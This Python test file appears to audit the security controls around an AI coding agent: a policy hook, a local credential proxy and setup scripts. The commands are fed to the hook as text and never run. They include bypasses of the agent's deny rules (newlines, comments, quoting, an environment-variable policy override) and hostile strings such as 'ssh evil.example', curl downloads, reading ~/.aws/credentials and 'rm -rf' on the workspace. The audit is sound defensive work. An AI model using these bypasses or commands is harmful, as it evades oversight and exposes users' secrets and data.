"""Laptop findings: policy hook, local proxy, Linux / macOS scripts.

Commands below are only TEXT given to the hook, which answers allow or deny. None of them is ever executed.
The root-level findings (E20-E24) are read from the code: proving them needs a disposable Linux / macOS machine."""
import contextlib
import http.client
import importlib.machinery
import importlib.util
import io
import json
import os
import pathlib
import posixpath
import re
import socket
import subprocess
import sys
import tempfile
import threading
import time
import types
import urllib.parse

from common import REPO, block, check, code_lines, need, run, text


def load(name, path):
    ld = importlib.machinery.SourceFileLoader(name, str(REPO / path))
    m = importlib.util.module_from_spec(importlib.util.spec_from_loader(name, ld))
    ld.exec_module(m)
    return m


def load_hook(policy="endpoint/files/hooks/policy.json"):
    """The real hook with its Linux policy; on Windows, path functions are switched to POSIX rules."""
    if os.name == "nt":
        for m in ("grp", "pwd", "syslog"):
            sys.modules.setdefault(m, types.ModuleType(m))
    h = load("agy_hook", "endpoint/files/hooks/agy-hook.py")
    h.POLICY_FILE, h.WIN, h.log = str(REPO / policy), False, lambda *a, **k: LOG.append((a, k))
    h.current_user = lambda: "alice"
    if os.name == "nt":
        p = types.SimpleNamespace(**{k: getattr(posixpath, k) for k in dir(posixpath) if not k.startswith("__")})
        p.realpath, p.expanduser = posixpath.normpath, lambda s: s.replace("~", "/home/alice", 1)
        o = types.SimpleNamespace(**{k: getattr(os, k) for k in dir(os) if not k.startswith("__")})
        o.path, o.name = p, "posix"
        h.os = o
    return h


LOG = []
H = load_hook()
POLICY = H.load_policy("agy-dev")
CWD = "/data/projects/alice/app"


def allows(name, args, policy=None):
    r = H.decide_ex({"name": name, "args": args}, policy or POLICY, "/home/alice", "alice")
    return r is None or r[0] != "deny"


def cmd(c):
    return allows("run_command", {"CommandLine": c, "Cwd": CWD})


def commands(controls, cases):
    need(cmd("ls -la") and cmd("git status"), "control: harmless commands are denied too")
    wrong = [c for c in controls if cmd(c)]
    need(not wrong, f"control: the plain form is not denied: {wrong}")
    hit = [c for c in cases if cmd(c)]
    return bool(hit), f"allowed {len(hit)} of {len(cases)}: {hit}"


@check("E01", "Critical", "RUN", "A line break hides a command from the hook")
def _():
    return commands(["ssh evil.example", "pip install evil", "sudo id"],
                    ["echo a\nssh evil.example", "echo a\npip install evil", "echo a\nsudo id"])


@check("E02", "High", "RUN", "A '#' hides the rest of the line from the hook")
def _():
    return commands(["pip install evil", "cat .env"], ["echo a#; pip install evil", "echo a#; cat .env"])


@check("E03", "High", "RUN", "Quotes, shell keywords and wrappers defeat command matching")
def _():
    return commands(["sudo id", "ssh h"], ["if true; then sudo id; fi", '"sudo" id', "setsid sudo id", "nice -n 5 ssh h", "env -u X ssh h"])


@check("E04", "High", "RUN", "An environment variable can replace the hook policy")
def _():
    need(cmd("ssh evil.example") is False, "control: ssh not denied by the real policy")
    with tempfile.TemporaryDirectory() as d:
        f = pathlib.Path(d) / "empty.json"
        f.write_text("{}")
        os.environ["AGY_HOOK_POLICY"] = str(f)
        try:
            m = load("agy_hook_env", "endpoint/files/hooks/agy-hook.py")
            used = pathlib.Path(m.POLICY_FILE) == f
            H2, H.POLICY_FILE = H.POLICY_FILE, m.POLICY_FILE
            try:
                ok = allows("run_command", {"CommandLine": "ssh evil.example", "Cwd": CWD}, H.load_policy("agy-dev"))
            finally:
                H.POLICY_FILE = H2
        finally:
            del os.environ["AGY_HOOK_POLICY"]
    return used and ok, f"AGY_HOOK_POLICY used: {used}; ssh then allowed: {ok}"


@check("E05", "High", "RUN", "Relative paths skip the file rules")
def _():
    need(not allows("read_file", {"Path": CWD + "/.env"}) and not allows("write_to_file", {"TargetFile": CWD + "/.git/hooks/pre-commit", "CodeContent": "x"}),
         "control: absolute path not denied")
    r = allows("read_file", {"Path": ".env"})
    w = allows("write_to_file", {"TargetFile": ".git/hooks/pre-commit", "CodeContent": "x"})
    return r or w, f"read .env allowed: {r}; write a git hook allowed: {w} (matters if the client accepts relative paths)"


@check("E06", "High", "RUN", "Common ways to write a path skip the secret-file rules")
def _():
    return commands(["cat ~/.aws/credentials", "cat .env"],
                    ["cat $HOME/.aws/credentials", "cd ~ && cat .aws/credentials", "cat .en*", "tar czf x.tgz -C ~ .aws"])


def hook_main(raw):
    old, argv = sys.stdin, sys.argv
    keep = H.group_name, H.elevated_session, H.review_bypass
    H.group_name, H.elevated_session, H.review_bypass = lambda: "agy-dev", lambda p: None, lambda d, p: None
    sys.stdin, sys.argv, out = io.StringIO(raw), ["hook", "PreToolUse"], io.StringIO()
    try:
        with contextlib.redirect_stdout(out):
            H.main()
        return json.loads(out.getvalue() or "{}").get("decision", "none")
    except Exception as e:  # noqa: BLE001
        return f"crash:{type(e).__name__}"
    finally:
        sys.stdin, sys.argv = old, argv
        H.group_name, H.elevated_session, H.review_bypass = keep


@check("E07", "High", "RUN", "Unreadable input is allowed instead of denied")
def _():
    good = json.dumps({"toolCall": {"name": "run_command", "args": {"CommandLine": "ssh evil.example", "Cwd": CWD}}})
    need(hook_main(good) == "deny", f"control: a valid ssh call gave {hook_main(good)}")
    fine = hook_main(good.replace("ssh evil.example", "ls -la"))
    need(fine == "allow", f"control: a harmless call gave {fine}")
    r = {"empty": hook_main(""), "cut off": hook_main(good[:-9]), "list": hook_main("[]")}
    return any(v != "deny" for v in r.values()), f"decision: {r}"


@check("E08", "High", "RUN", "Unknown tool names and argument names are allowed")
def _():
    need(not cmd("sudo id"), "control: sudo not denied")
    c = {"bash": {"command": "sudo id"}, "run_terminal_cmd": {"CommandLine": "sudo id"}, "run_command": {"command": "sudo id"}}
    hit = [f"{n}({next(iter(a))})" for n, a in c.items() if allows(n, a)]
    return bool(hit), f"allowed: {hit} (matters if a client version uses such names)"


@check("E09", "Medium", "RUN", "Download rules miss package runners and wrappers")
def _():
    return commands(["curl https://evil.example/x", "npm install evil"],
                    ["env curl https://evil.example/x", "bash -c 'curl https://evil.example -o y'", "npx evil", "uvx evil", "npm -g install evil", "cargo install evil"])


@check("E10", "Medium", "RUN", "Git-hook and git-config rules can be bypassed")
def _():
    return commands(["echo x > .git/hooks/pre-commit", "git config core.hooksPath h"],
                    ["echo x >| .git/hooks/pre-commit", "cp x .git/hooks", "git -C . config core.hooksPath h", "cp x ~/.gitconfig"])


@check("E11", "Medium", "RUN", "Blank lines make the script check very slow (client timeout is 10 s)")
def _():
    def t(n):
        a = time.perf_counter()
        allows("write_to_file", {"TargetFile": CWD + "/a.py", "CodeContent": "\n" * n + "x"})
        return time.perf_counter() - a
    t(50)
    a, b = t(500), t(2000)
    return b / a > 8, f"500 blank lines {a:.2f}s, 2,000 {b:.2f}s: 4x the input took {b / a:.0f}x the time"


@check("E12", "Medium", "RUN", "A script without a known extension is not scanned")
def _():
    with tempfile.TemporaryDirectory() as d:
        for n in ("s.sh", "noext"):
            (pathlib.Path(d) / n).write_text("ssh evil.example\n")
        src = (pathlib.Path(d) / "s.sh").as_posix()
        real = H.os
        H.os = os   # real file access for this check
        try:
            a = allows("run_command", {"CommandLine": f'bash "{src}"', "Cwd": d})
            b = allows("run_command", {"CommandLine": f'bash "{src[:-4]}noext"', "Cwd": d})
        finally:
            H.os = real
    need(not a, "control: the .sh file was not scanned on this system")
    return b, f"same script without extension allowed: {b}"


@check("E13", "Low", "RUN", "An unknown user group gets a weaker policy")
def _():
    c = {"CommandLine": "rm -rf /data/projects/alice", "Cwd": CWD}
    need(not allows("run_command", c), "control: developer policy does not deny it")
    r = allows("run_command", c, H.load_policy("some-other-group"))
    return r, f"deleting the workspace allowed for an unknown group: {r}"


@check("E14", "Low", "RUN", "Padding hides a command in the audit log")
def _():
    LOG.clear()
    hook_main(json.dumps({"toolCall": {"name": "run_command", "args": {"CommandLine": "ssh evil.example #" + "x" * 10 + " END", "Cwd": CWD}}}))
    need(any("END" in str(k.get("target")) for _, k in LOG), "control: a short command is not logged in full")
    LOG.clear()
    hook_main(json.dumps({"toolCall": {"name": "run_command", "args": {"CommandLine": "ssh " + "x" * 300 + " END", "Cwd": CWD}}}))
    need(LOG, "nothing was logged")
    cut = not any("END" in str(k) for _, k in LOG)
    return cut, f"end of a 300-character command missing from the log: {cut}"


@check("E15", "Medium", "RUN", "Enrolment copies a user's own settings into the group policy")
def _():
    m = re.search(r"<<'EOF'\n(import json, sys.*?)\nEOF", text("endpoint/files/agy-enroll.sh"), re.S)
    need(m, "merge code not found in agy-enroll.sh")
    with tempfile.TemporaryDirectory() as d:
        d = pathlib.Path(d)
        pol = json.loads(text("endpoint/files/policies/agy-dev.settings.json"))
        (d / "p.json").write_text(json.dumps(pol))
        (d / "u.json").write_text(json.dumps({**pol, "toolPermission": "x-user", "agentMode": "x-user"}))
        (d / "m.py").write_text(m.group(1))
        subprocess.run([sys.executable, "-I", "-B", str(d / "m.py"), str(d / "p.json"), str(d / "u.json")], check=True, capture_output=True, timeout=20)
        new = json.loads((d / "p.json").read_text())
    need(new.get("toolPermission") != "x-user", "control: a protected key was copied")
    return new.get("agentMode") == "x-user", f"user's agentMode is now in the group policy: {new.get('agentMode') == 'x-user'}"


PROXY = {}


def proxy():
    """The real local proxy on a random loopback port, talking to a fake gateway on another one."""
    if PROXY:
        return PROXY
    c = load("agy_credproxy", "endpoint/files/credproxy/agy-credproxy.py")
    up = socket.create_server(("127.0.0.1", 0))
    seen, mode, who = [], {"v": "ok"}, {"v": ("contractor", "agy-contractor", "x")}

    def fake_gateway():
        while True:
            k, _ = up.accept()
            k.settimeout(0.5)
            d = b""
            with contextlib.suppress(OSError):
                while x := k.recv(65536):
                    d += x
            seen.append(d)
            with contextlib.suppress(OSError):
                if mode["v"] == "ok":
                    k.sendall(b"HTTP/1.1 200 OK\r\nContent-Length: 2\r\n\r\nok")
                else:
                    k.sendall(b"HTTP/1.1 200 OK\r\nTransfer-Encoding: chunked\r\n\r\n5\r\nhello\r\n")
                    time.sleep(3)
            k.close()

    class Conn(http.client.HTTPConnection):
        def __init__(self, h, p, timeout=None, context=None):
            super().__init__("127.0.0.1", up.getsockname()[1], timeout=2)
    c.WIN, c.DEVICE_AUTH = False, "gce"
    c.identity, c.policy_ready, c.device_token = lambda p: who["v"], lambda u, r: (True, ""), lambda: "TEST-DEVICE-TOKEN"
    c.gateway, c.log = lambda: urllib.parse.urlsplit("https://gw.example"), lambda *a, **k: None
    c.http = types.SimpleNamespace(client=types.SimpleNamespace(HTTPSConnection=Conn, HTTPException=http.client.HTTPException))
    s = c.Server(("127.0.0.1", 0), c.Handler)
    s.daemon_threads = True
    for f in (fake_gateway, s.serve_forever):
        threading.Thread(target=f, daemon=True).start()
    PROXY.update(port=s.server_address[1], seen=seen, mode=mode, who=who)
    return PROXY


def raw(data, wait=4):
    with socket.create_connection(("127.0.0.1", proxy()["port"]), timeout=wait) as k:
        k.sendall(data)
        out = b""
        with contextlib.suppress(OSError):
            while x := k.recv(65536):
                out += x
    return out


@check("E16", "Medium", "RUN", "Local proxy forwards a full URL together with the device token")
def _():
    p = proxy()
    raw(b"GET /v1beta/models HTTP/1.1\r\nHost: x\r\nConnection: close\r\n\r\n")
    need(p["seen"] and p["seen"][-1].startswith(b"GET /v1beta/models"), "control: a normal request was not forwarded")
    n = len(p["seen"])
    raw(b"GET https://other.example/x HTTP/1.1\r\nHost: x\r\nConnection: close\r\n\r\n")
    got = p["seen"][-1] if len(p["seen"]) > n else b""
    leak = b"https://other.example" in got.split(b"\r\n")[0] and b"TEST-DEVICE-TOKEN" in got
    return leak, f"sent upstream unchanged with the token: {leak} (impact depends on the front end)"


@check("E17", "Low", "RUN", "Local proxy writes a second response into a broken stream")
def _():
    p = proxy()
    p["mode"]["v"] = "stall"
    try:
        r = raw(b"GET /a HTTP/1.1\r\nHost: x\r\n\r\n", 6)
    finally:
        p["mode"]["v"] = "ok"
    need(b"hello" in r, "control: the stream did not start")
    return r.count(b"HTTP/1.1") > 1, f"HTTP responses on one request: {r.count(b'HTTP/1.1')}"


@check("E18", "Medium", "RUN", "Local proxy reads an unlimited body before it rejects the caller")
def _():
    p = proxy()
    p["who"]["v"] = None
    try:
        need(b" 403 " in raw(b"GET /a HTTP/1.1\r\nHost: x\r\nConnection: close\r\n\r\n"), "control: an unknown caller was not rejected")
        with socket.create_connection(("127.0.0.1", p["port"]), timeout=1.5) as k:
            k.sendall(b"POST /a HTTP/1.1\r\nHost: x\r\nContent-Length: 4000000000\r\n\r\n")
            sent = 0
            try:
                for _ in range(24):
                    k.sendall(b"A" * 1048576)
                    sent += 1
                early = bool(k.recv(20))
            except (TimeoutError, socket.timeout):
                early = False
            except OSError:
                early = True
    finally:
        p["who"]["v"] = ("contractor", "agy-contractor", "x")
    return sent == 24 and not early, f"accepted {sent} MiB from a rejected caller before any answer"


# --------------------------------------------------------------------------------------------- read from the code
@check("E20", "Critical", "CODE", "macOS: root changes ownership inside user-owned folders")
def _():
    s = code_lines(text("poc/install-macos.sh"))
    need("--repair" in s and "<integer>300</integer>" in s, "the repeating root job was not found")
    ln = next((x.strip() for x in s.splitlines() if re.search(r'\bchown "\$u" "\$home/projects"', x)), "")
    safe = "chown -h" in s or re.search(r"-L \"\$home/projects\"", s)
    return bool(ln) and not safe, f"root runs every 300 s: {ln[:70] or 'not found'}...; symlink check: {bool(safe)}"


@check("E21", "Critical", "CODE", "Linux: root changes ownership inside user-owned folders")
def _():
    s = code_lines(text("endpoint/files/agy-policy-apply.sh"))
    a = 'chown root:"$grp" "$home/.gemini" "$cfg_dir"' in s
    b = '> "$ob.new"' in s
    safe = "chown -h" in s or "runuser" in s or '-L "$home/.gemini"' in s
    return (a or b) and not safe, f"root chown in the home folder: {a}; root writes in a user folder: {b}; symlink check: {bool(safe)}"


@check("E22", "High", "CODE", "Linux: root writes desktop files and .xsession in the user's home")
def _():
    a = 'chown "$u:$g" "$h"/Desktop/*.desktop' in code_lines(text("endpoint/bootstrap.sh"))
    b = '> "$h/.xsession"; chown' in code_lines(text("endpoint/files/xrdp/agy-xrdp-setup.sh"))
    return a or b, f"Desktop: {a}; .xsession: {b}"


@check("E23", "High", "CODE", "Linux firewall matches only the main group, not the user")
def _():
    s = code_lines(text("endpoint/files/nftables/agy_policy.nft"))
    need("skgid" in s, "group rules not found")
    multi = "chrome-remote-desktop" in text("endpoint/bootstrap.sh")
    return "skuid" not in s and "policy accept" in s and multi, f"user match: {'skuid' in s}; default accept: {'policy accept' in s}; personas in extra groups: {multi}"


@check("E24", "High", "CODE", "Linux: remote desktop is enabled before the protections")
def _():
    s = code_lines(text("endpoint/bootstrap.sh"))
    at = {k: s.find(v) for k, v in {"xrdp": "/usr/local/sbin/agy-xrdp-setup ||", "cli": "\ninstall_cli\n", "apparmor": "apparmor_parser -r -W", "nftables": "systemctl restart nftables"}.items()}
    need(min(at.values()) >= 0, f"steps not found: {at}")
    return at["xrdp"] < at["cli"] < min(at["apparmor"], at["nftables"]) and "set -euo pipefail" in s, "order: " + " > ".join(sorted(at, key=at.get)) + " (a failed step stops the script)"


@check("E25", "Medium", "CODE", "AppArmor profile allows any mount")
def _():
    s = code_lines(text("endpoint/files/apparmor/antigravity-agent"))
    m = bool(re.search(r"^\s*mount,\s*$", s, re.M))
    return m and "sys_admin" in s, f"unrestricted mount: {m}; sys_admin: {'sys_admin' in s}"


@check("E26", "Medium", "CODE", "macOS hook policy keeps the Linux workspace path")
def _():
    p = "/data/projects/" in text("endpoint/files/hooks/policy.json")
    s = [x for x in code_lines(text("poc/install-macos.sh")).splitlines() if "policy.json" in x and "/data/projects" in x]
    return p and not s, f"Linux path in the hook policy: {p}; rewritten by the installer: {bool(s)}"


@check("E27", "Medium", "CODE", "Workstations run unsigned scripts and downloads as root")
def _():
    s = code_lines(text("endpoint/bootstrap.sh"))
    a, b = "gcloud storage rsync" in s, bool(re.search(r"curl [^\n]*\| *bash", s))
    signed = "asymmetric-verify" in s or "openssl dgst" in s or "gpg --verify" in s
    return (a or b) and not signed, f"scripts copied from a bucket at boot: {a}; download piped to bash: {b}; signature check: {signed}"


@check("E28", "Medium", "CODE", "POC script executes a settings file restored from a bucket")
def _():
    a = 'source "$ANSWERS"' in code_lines(text("poc/poc-gateway.sh"))
    b = bool(re.search(r"answers\\?\.env", text("poc/remote_state.py")))
    return a and b, f"file is sourced: {a}; restored from the bucket: {b}"


if __name__ == "__main__":
    run("Laptops (hook, proxy, Linux / macOS)")
